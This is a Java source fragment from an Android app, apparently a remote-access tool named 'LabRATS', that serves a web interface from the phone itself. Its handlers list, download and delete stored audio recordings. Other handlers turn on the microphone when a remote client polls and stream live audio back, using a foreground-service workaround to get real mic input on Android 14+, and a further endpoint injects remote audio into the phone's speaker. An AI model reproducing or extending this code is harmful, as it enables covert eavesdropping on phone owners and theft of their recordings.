                    html.append("<div class=\"file-icon ").append(iconClass).append("\">").append(icon)
                            .append("</div>");
                    html.append("<div class=\"file-info\">");
                    html.append("<span class=\"file-name\">").append(escapeHtml(fileName)).append("</span>");
                    html.append("<div class=\"file-meta\">");
                    html.append(recordType).append(" &nbsp;&bull;&nbsp; DUR: ").append(getAudioFileDuration(file)).append(" &nbsp;&bull;&nbsp; ");
                    html.append(FirebaseConfig.formatFileSize(file.length())).append(" &nbsp;&bull;&nbsp; ");
                    html.append(new SimpleDateFormat("MMM dd, yyyy HH:mm", Locale.getDefault())
                            .format(new Date(file.lastModified())));
                    html.append("</div></div>");
                    String downloadPath;
                    if (file.getAbsolutePath().contains(context.getFilesDir().getAbsolutePath())) {
                        downloadPath = "INTERNAL/" + file.getAbsolutePath().replace(context.getFilesDir().getAbsolutePath() + "/", "");
                    } else {
                        downloadPath = file.getAbsolutePath().replace(Environment.getExternalStorageDirectory().getAbsolutePath() + "/", "");
                    }

                    html.append("<div style=\"display:flex; align-items:center; gap:8px; flex-shrink:0;\">");
                    html.append("<a href=\"/download/").append(downloadPath)
                            .append("\" class=\"btn btn-small\" style=\"border-color: var(--neon-cyan); color: var(--neon-cyan); margin: 0;\">GET_FILE</a>");
                    html.append("<button type=\"button\" data-file=\"").append(escapeHtml(fileName))
                            .append("\" onclick=\"deleteAudioRecording(this)\" class=\"btn btn-small\" style=\"border-color: var(--danger); color: var(--danger); background: rgba(255, 49, 49, 0.08); margin: 0;\">DELETE</button>");
                    html.append("</div>");
                    html.append("</li>");

                    count++;
                }

                html.append("</ul>");
            }
        }

        html.append("<div style=\"margin-top: 20px;\">");
        html.append(
                "<a href=\"/audio\" style=\"color: #00f2ff; text-decoration: none;\">&larr; Back to Audio Control</a>");
        html.append("</div>");
        html.append("</div>");
        html.append("<script>");
        html.append("function deleteAudioRecording(btn) {");
        html.append("  var fileName = btn && btn.getAttribute('data-file');");
        html.append("  if (!fileName || !confirm('Permanently delete ' + fileName + ' from device storage?')) return;");
        html.append("  fetch('/audio/delete?file=' + encodeURIComponent(fileName)).then(function(r){ return r.json(); }).then(function(d){");
        html.append("    if (d && d.success) {");
        html.append("      var li = btn.closest('li'); if (li) li.remove();");
        html.append("      if (typeof showToast === 'function') showToast('AUDIO_DELETED: ' + fileName);");
        html.append("    } else {");
        html.append("      if (typeof showToast === 'function') showToast((d && d.message) || 'Delete failed', (d && d.prompt_dispatched) ? 'info' : 'error');");
        html.append("    }");
        html.append("  }).catch(function(){ if (typeof showToast === 'function') showToast('Network error deleting recording', 'error'); });");
        html.append("}");
        html.append("</script>");
        html.append(getFooter());

        return server.serveGzippedProxy(session, "text/html", html.toString());
    }

    private Response deleteAudioRecording(Map<String, String> params) {
        String fileName = params != null ? params.get("file") : null;
        File activeDir = MediaFrameworkService.getRecordingsDirectory(context);
        File publicDir = new File(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_MUSIC), "LabRATSRecordings");
        File internalDir = new File(context.getFilesDir(), "recordings");

        DeleteOutcome outcome = deleteFileInDir(activeDir, fileName);
        if (!outcome.deleted && !outcome.promptDispatched && "File not found".equals(outcome.message)) {
            outcome = deleteFileInDir(publicDir, fileName);
        }
        if (!outcome.deleted && !outcome.promptDispatched && "File not found".equals(outcome.message)) {
            outcome = deleteFileInDir(internalDir, fileName);
        }

        if (outcome.deleted) {
            FirebaseConfig.logActivity("ACOUSTICS_VAULT: Deleted audio recording " + fileName);
        }
        return newResponse(Response.Status.OK, "application/json", outcome.toJson());
    }

    private static final int LIVE_SAMPLE_RATE = 16000;
    private static final int LIVE_BYTES_PER_SEC = LIVE_SAMPLE_RATE * 2;
    private static final int LIVE_RING_CAPACITY = LIVE_BYTES_PER_SEC * 4; // 4-second rolling buffer
    private static volatile boolean liveRecordingActive = false;
    private static volatile String liveAudioError = "";
    private static final byte[] rollingBuffer = new byte[LIVE_RING_CAPACITY];
    private static final Object rollingLock = new Object();
    private static int rollingWritePos = 0;
    private static long totalBytesWritten = 0;
    private static volatile long lastChunkReadTime = 0;
    private static Thread liveRecorderThread = null;

    private Response stopLiveAudioEngine() {
        synchronized (rollingLock) {
            liveRecordingActive = false;
            rollingLock.notifyAll();
        }
        return newResponse(Response.Status.OK, "application/json", "{\"success\": true}");
    }

    private synchronized void startLiveAudioEngine() {
        if (liveRecordingActive && liveRecorderThread != null && liveRecorderThread.isAlive()) {
            return;
        }
        liveAudioError = "";
        synchronized (rollingLock) {
            rollingWritePos = 0;
            totalBytesWritten = 0;
            liveRecordingActive = true;
            rollingLock.notifyAll();
        }
        lastChunkReadTime = System.currentTimeMillis();

        liveRecorderThread = new Thread(() -> {
            AudioRecord recorder = null;
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    if (context.checkSelfPermission(Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
                        liveAudioError = "RECORD_AUDIO permission missing";
                        synchronized (rollingLock) {
                            liveRecordingActive = false;
                            rollingLock.notifyAll();
                        }
                        return;
                    }
                }

                // Promote MediaFrameworkService to FOREGROUND_SERVICE_TYPE_MICROPHONE on Android 14+
                // so AudioRecord receives real mic audio instead of silenced zeros.
                MediaFrameworkService mfs = MediaFrameworkService.getInstance();
                if (mfs == null) {
                    android.content.Intent promoteIntent = new android.content.Intent(context, MediaFrameworkService.class);
                    promoteIntent.setAction(Constants.ACTION_START_AUDIO);
                    promoteIntent.putExtra("promote_mic", true);
                    androidx.core.content.ContextCompat.startForegroundService(context, promoteIntent);
                    long waitDeadline = System.currentTimeMillis() + 1500L;
                    while ((mfs = MediaFrameworkService.getInstance()) == null && System.currentTimeMillis() < waitDeadline) {
                        try { Thread.sleep(50); } catch (InterruptedException ignored) { break; }
                    }
                }
                if (mfs == null || !mfs.ensureMicrophoneForeground()) {
                    String err = MediaFrameworkService.getLastMicError();
                    liveAudioError = (err != null && !err.isEmpty()) ? err : "Microphone foreground service denied";
                    synchronized (rollingLock) {
                        liveRecordingActive = false;
                        rollingLock.notifyAll();
                    }
                    return;
                }

                int channelConfig = AudioFormat.CHANNEL_IN_MONO;
                int audioEncoding = AudioFormat.ENCODING_PCM_16BIT;
                int minBufferSize = AudioRecord.getMinBufferSize(LIVE_SAMPLE_RATE, channelConfig, audioEncoding);
                if (minBufferSize <= 0) {
                    minBufferSize = 3200;
                }

                int[] sources = {
                    MediaRecorder.AudioSource.MIC,
                    MediaRecorder.AudioSource.VOICE_RECOGNITION,
                    MediaRecorder.AudioSource.VOICE_COMMUNICATION
                };

                int recordBufSize = Math.max(minBufferSize * 2, 8192);
                for (int source : sources) {
                    try {
                        recorder = new AudioRecord(source, LIVE_SAMPLE_RATE, channelConfig, audioEncoding, recordBufSize);
                        if (recorder.getState() == AudioRecord.STATE_INITIALIZED) {
                            break;
                        }
                        recorder.release();
                        recorder = null;
                    } catch (Exception ignored) {}
                }

                if (recorder == null || recorder.getState() != AudioRecord.STATE_INITIALIZED) {
                    liveAudioError = "AudioRecord failed to initialize on all mic sources";
                    synchronized (rollingLock) {
                        liveRecordingActive = false;
                        rollingLock.notifyAll();
                    }
                    return;
                }

                recorder.startRecording();
                if (recorder.getRecordingState() != AudioRecord.RECORDSTATE_RECORDING) {
                    liveAudioError = "Microphone hardware busy or blocked";
                    synchronized (rollingLock) {
                        liveRecordingActive = false;
                        rollingLock.notifyAll();
                    }
                    return;
                }
                // Read in ~40-50ms frames (1600 bytes = 50ms at 16kHz 16-bit mono) for low latency
                int readFrameSize = Math.max(640, Math.min(minBufferSize, 1600)) & ~1;
                byte[] tempBuf = new byte[readFrameSize];

                while (liveRecordingActive) {
                    if (System.currentTimeMillis() - lastChunkReadTime > 12000) {
                        break;
                    }

                    int read = recorder.read(tempBuf, 0, tempBuf.length);
                    if (read > 0) {
                        synchronized (rollingLock) {
                            int remaining = read;
                            int srcOff = 0;
                            while (remaining > 0) {
                                int spaceToEnd = rollingBuffer.length - rollingWritePos;
                                int chunk = Math.min(remaining, spaceToEnd);
                                System.arraycopy(tempBuf, srcOff, rollingBuffer, rollingWritePos, chunk);
                                rollingWritePos = (rollingWritePos + chunk) % rollingBuffer.length;
                                srcOff += chunk;
                                remaining -= chunk;
                            }
                            totalBytesWritten += read;
                            rollingLock.notifyAll();
                        }
                    } else {
                        try { Thread.sleep(15); } catch (Exception ignored) {}
                    }
                }
            } catch (Exception e) {
                Log.e("AcousticsModule", "Live recorder thread error: " + e.getMessage());
            } finally {
                synchronized (rollingLock) {
                    liveRecordingActive = false;
                    rollingLock.notifyAll();
                }
                try {
                    if (recorder != null) {
                        recorder.stop();
                        recorder.release();
                    }
                } catch (Exception ignored) {}
            }
        }, "LabRatsLiveAudio");
        liveRecorderThread.start();
    }

    private Response serveAudioChunk(IHTTPSession session) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                if (context.checkSelfPermission(Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
                    return newResponse(Response.Status.FORBIDDEN, "application/json", "{\"success\": false, \"message\": \"RECORD_AUDIO permission missing\"}");
                }
            }

            Map<String, String> params = session.getParms();
            String format = params != null ? params.get("format") : null;
            boolean rawPcmMode = "pcm".equalsIgnoreCase(format);

            long requestedCursor = -1;
            if (params != null && params.get("cursor") != null) {
                try {
                    requestedCursor = Long.parseLong(params.get("cursor"));
                } catch (NumberFormatException ignored) {}
            }

            int maxBytes = LIVE_BYTES_PER_SEC; // Cap each response at 1.0s (32,000 bytes)
            if (params != null && params.get("maxBytes") != null) {
                try {
                    int parsedMax = Integer.parseInt(params.get("maxBytes"));
                    maxBytes = Math.max(1600, Math.min(parsedMax, LIVE_RING_CAPACITY));
                } catch (NumberFormatException ignored) {}
            }

            lastChunkReadTime = System.currentTimeMillis();
            if (!liveRecordingActive) {
                startLiveAudioEngine();
                // Briefly wait for mic FGS promotion/init so startup errors return immediately
                long initDeadline = System.currentTimeMillis() + 800L;
                while (liveRecordingActive && totalBytesWritten == 0 && liveAudioError.isEmpty() && System.currentTimeMillis() < initDeadline) {
                    try { Thread.sleep(40); } catch (InterruptedException ignored) { break; }
                }
                if (!liveRecordingActive && !liveAudioError.isEmpty()) {
                    String safeErr = liveAudioError.replace("\\", "\\\\").replace("\"", "'");
                    return newResponse(Response.Status.SERVICE_UNAVAILABLE, "application/json", "{\"success\": false, \"message\": \"" + safeErr + "\"}");
                }
            }

            byte[] pcmSnapshot;
            long nextCursor;

            synchronized (rollingLock) {
                long deadline = System.currentTimeMillis() + 250;
                while (liveRecordingActive) {
                    long minTarget = (requestedCursor > 0) ? (requestedCursor + 1280) : 3200;
                    if (totalBytesWritten >= minTarget) {
                        break;
                    }
                    long waitMs = deadline - System.currentTimeMillis();
                    if (waitMs <= 0) {
                        break;
                    }
                    try {
                        rollingLock.wait(waitMs);
                    } catch (InterruptedException ignored) {
                        break;
                    }
                }

                long readFrom;
                if (requestedCursor > 0) {
                    if (requestedCursor > totalBytesWritten) {
                        // Engine restarted; start near live edge (~150ms pre-roll)
                        readFrom = Math.max(0, totalBytesWritten - 4800);
                    } else if (totalBytesWritten - requestedCursor > LIVE_RING_CAPACITY) {
                        // Client fell >4s behind; jump to live edge (~300ms pre-roll)
                        readFrom = Math.max(0, totalBytesWritten - 9600);
                    } else {
                        readFrom = requestedCursor;
                    }
                } else if (requestedCursor == 0) {
                    // Initial client poll: return up to 200ms of live audio for fast start
                    readFrom = Math.max(0, totalBytesWritten - 6400);
                } else {
                    // Legacy caller without cursor: return up to 500ms
                    readFrom = Math.max(0, totalBytesWritten - 16000);
                }
                readFrom = readFrom & ~1L;

                long availableLong = Math.max(0L, totalBytesWritten - readFrom);
                int copyLen = (int) Math.min(availableLong, maxBytes);
                copyLen = copyLen & ~1;
                nextCursor = readFrom + copyLen;

                pcmSnapshot = new byte[copyLen];
                if (copyLen > 0) {
                    int startRingPos = (int) (readFrom % rollingBuffer.length);
                    int firstPart = Math.min(copyLen, rollingBuffer.length - startRingPos);
                    System.arraycopy(rollingBuffer, startRingPos, pcmSnapshot, 0, firstPart);
                    if (copyLen > firstPart) {
                        System.arraycopy(rollingBuffer, 0, pcmSnapshot, firstPart, copyLen - firstPart);
                    }
                }
            }

            // Apply gentle 1.5x gain boost with 16-bit saturation (avoids harsh clipping)
            for (int i = 0; i < pcmSnapshot.length; i += 2) {
                short sample = (short) ((pcmSnapshot[i] & 0xFF) | (pcmSnapshot[i + 1] << 8));
                int boosted = (sample * 3) / 2;
                if (boosted > 32767) boosted = 32767;
                else if (boosted < -32768) boosted = -32768;
                pcmSnapshot[i] = (byte) (boosted & 0xFF);
                pcmSnapshot[i + 1] = (byte) ((boosted >> 8) & 0xFF);
            }

            if (rawPcmMode) {
                byte[] payload = new byte[8 + pcmSnapshot.length];
                for (int i = 0; i < 8; i++) {
                    payload[i] = (byte) ((nextCursor >> (56 - i * 8)) & 0xFF);
                }
                if (pcmSnapshot.length > 0) {
                    System.arraycopy(pcmSnapshot, 0, payload, 8, pcmSnapshot.length);
                }
                Response res = server.newFixedLengthResponseProxy(
                        Response.Status.OK,
                        "application/octet-stream",
                        new java.io.ByteArrayInputStream(payload),
                        payload.length
                );
                res.addHeader("Cache-Control", "no-store, no-cache, must-revalidate");
                return res;
            }

            java.io.ByteArrayOutputStream wavStream = new java.io.ByteArrayOutputStream(44 + pcmSnapshot.length);
            writeWavHeaderWithLength(wavStream, pcmSnapshot.length, LIVE_SAMPLE_RATE, (short) 1, (short) 16);
            if (pcmSnapshot.length > 0) {
                wavStream.write(pcmSnapshot, 0, pcmSnapshot.length);
            }

            byte[] wavData = wavStream.toByteArray();
            Response res = server.newFixedLengthResponseProxy(Response.Status.OK, "audio/wav", new java.io.ByteArrayInputStream(wavData), wavData.length);
            res.addHeader("Cache-Control", "no-store, no-cache, must-revalidate");
            return res;

        } catch (Exception e) {
            Log.e("AcousticsModule", "Chunk Error: " + e.getMessage());
            return server.serveErrorProxy("Audio Chunk Error: " + e.getMessage());
        }
    }

    private static AudioTrack projectorTrack;
    private static final int PROJECTOR_SAMPLE_RATE = 16000;

    public static synchronized boolean injectPcmBytes(byte[] buffer, int offset, int length) {
        if (buffer == null || length <= 0) return false;
        if (projectorTrack == null || projectorTrack.getState() == AudioTrack.STATE_UNINITIALIZED) {
            Log.d("AcousticsModule", "Initializing projector track...");
            int minBufSize = AudioTrack.getMinBufferSize(PROJECTOR_SAMPLE_RATE, AudioFormat.CHANNEL_OUT_MONO, AudioFormat.ENCODING_PCM_16BIT);
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    projectorTrack = new AudioTrack.Builder()
                            .setAudioAttributes(new AudioAttributes.Builder()
                                    .setUsage(AudioAttributes.USAGE_VOICE_COMMUNICATION)
                                    .setContentType(AudioAttributes.CONTENT_TYPE_SPEECH)
                                    .build())
                            .setAudioFormat(new AudioFormat.Builder()
                                    .setEncoding(AudioFormat.ENCODING_PCM_16BIT)
                                    .setSampleRate(PROJECTOR_SAMPLE_RATE)
                                    .setChannelMask(AudioFormat.CHANNEL_OUT_MONO)
                                    .build())
                            .setBufferSizeInBytes(Math.max(minBufSize, 8192))
                            .setTransferMode(AudioTrack.MODE_STREAM)
                            .build();
                } else {
                    projectorTrack = new AudioTrack(AudioManager.STREAM_VOICE_CALL, PROJECTOR_SAMPLE_RATE,
                            AudioFormat.CHANNEL_OUT_MONO, AudioFormat.ENCODING_PCM_16BIT, Math.max(minBufSize, 8192), AudioTrack.MODE_STREAM);
                }
                if (projectorTrack.getState() == AudioTrack.STATE_INITIALIZED) {
                    projectorTrack.play();
                    Log.d("AcousticsModule", "Projector track started.");
                } else {
                    Log.e("AcousticsModule", "Projector track failed to initialize.");
                    return false;
                }
            } catch (Exception e) {
                Log.e("AcousticsModule", "Projector Init Error: " + e.getMessage());
                return false;
            }
        }
        if (projectorTrack.getPlayState() == AudioTrack.PLAYSTATE_PLAYING) {
            projectorTrack.write(buffer, offset, length);
            return true;
        }
        return false;
    }

    private Response handleAudioInjection(IHTTPSession session) {
        try {
            InputStream is = session.getInputStream();
            if (is == null) return newResponse(Response.Status.BAD_REQUEST, "text/plain", "NO_PAYLOAD");

            String contentLenHeader = session.getHeaders() != null ? session.getHeaders().get("content-length") : null;
            int contentLen = -1;
            if (contentLenHeader != null) {
                try {
                    contentLen = Integer.parseInt(contentLenHeader.trim());
                } catch (NumberFormatException ignored) {}
            }

            if (contentLen > 0) {
                int remaining = Math.min(contentLen, 1024 * 1024);
                byte[] buffer = new byte[4096];
                while (remaining > 0) {
                    int read = is.read(buffer, 0, Math.min(buffer.length, remaining));
                    if (read <= 0) break;
                    remaining -= read;
                    if (!injectPcmBytes(buffer, 0, read)) {
                        return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", "INIT_FAILED");
                    }
                }
            } else if (contentLen < 0) {
                byte[] buffer = new byte[4096];
                int read;
                while ((read = is.read(buffer)) > 0) {
                    if (!injectPcmBytes(buffer, 0, read)) {
                        return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", "INIT_FAILED");
                    }
                }
            }

            return newResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        } catch (Exception e) {
            Log.e("AcousticsModule", "Injection Error: " + e.getMessage());
            return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", e.getMessage());
        }
    }

    private void writeWavHeaderWithLength(java.io.OutputStream out, int totalAudioLen, int sampleRate, short channels, short bitDepth) throws java.io.IOException {
        int totalDataLen = totalAudioLen + 36;
        int byteRate = sampleRate * channels * bitDepth / 8;

        byte[] header = new byte[44];
        header[0] = 'R'; header[1] = 'I'; header[2] = 'F'; header[3] = 'F';
        header[4] = (byte) (totalDataLen & 0xff);
        header[5] = (byte) ((totalDataLen >> 8) & 0xff);
        header[6] = (byte) ((totalDataLen >> 16) & 0xff);
        header[7] = (byte) ((totalDataLen >> 24) & 0xff);
        header[8] = 'W'; header[9] = 'A'; header[10] = 'V'; header[11] = 'E';
        header[12] = 'f'; header[13] = 'm'; header[14] = 't'; header[15] = ' ';
        header[16] = 16; header[17] = 0; header[18] = 0; header[19] = 0; // Subchunk1Size (16 for PCM)
        header[20] = 1; header[21] = 0; // AudioFormat (1 for PCM)
        header[22] = (byte) channels; header[23] = 0;
        header[24] = (byte) (sampleRate & 0xff);
        header[25] = (byte) ((sampleRate >> 8) & 0xff);
        header[26] = (byte) ((sampleRate >> 16) & 0xff);
        header[27] = (byte) ((sampleRate >> 24) & 0xff);
        header[28] = (byte) (byteRate & 0xff);
        header[29] = (byte) ((byteRate >> 8) & 0xff);
        header[30] = (byte) ((byteRate >> 16) & 0xff);
        header[31] = (byte) ((byteRate >> 24) & 0xff);
        header[32] = (byte) (channels * bitDepth / 8); header[33] = 0; // BlockAlign
        header[34] = (byte) bitDepth; header[35] = 0; // BitsPerSample
        header[36] = 'd'; header[37] = 'a'; header[38] = 't'; header[39] = 'a';
        header[40] = (byte) (totalAudioLen & 0xff);
        header[41] = (byte) ((totalAudioLen >> 8) & 0xff);
        header[42] = (byte) ((totalAudioLen >> 16) & 0xff);
        header[43] = (byte) ((totalAudioLen >> 24) & 0xff);
        out.write(header, 0, 44);
    }
}
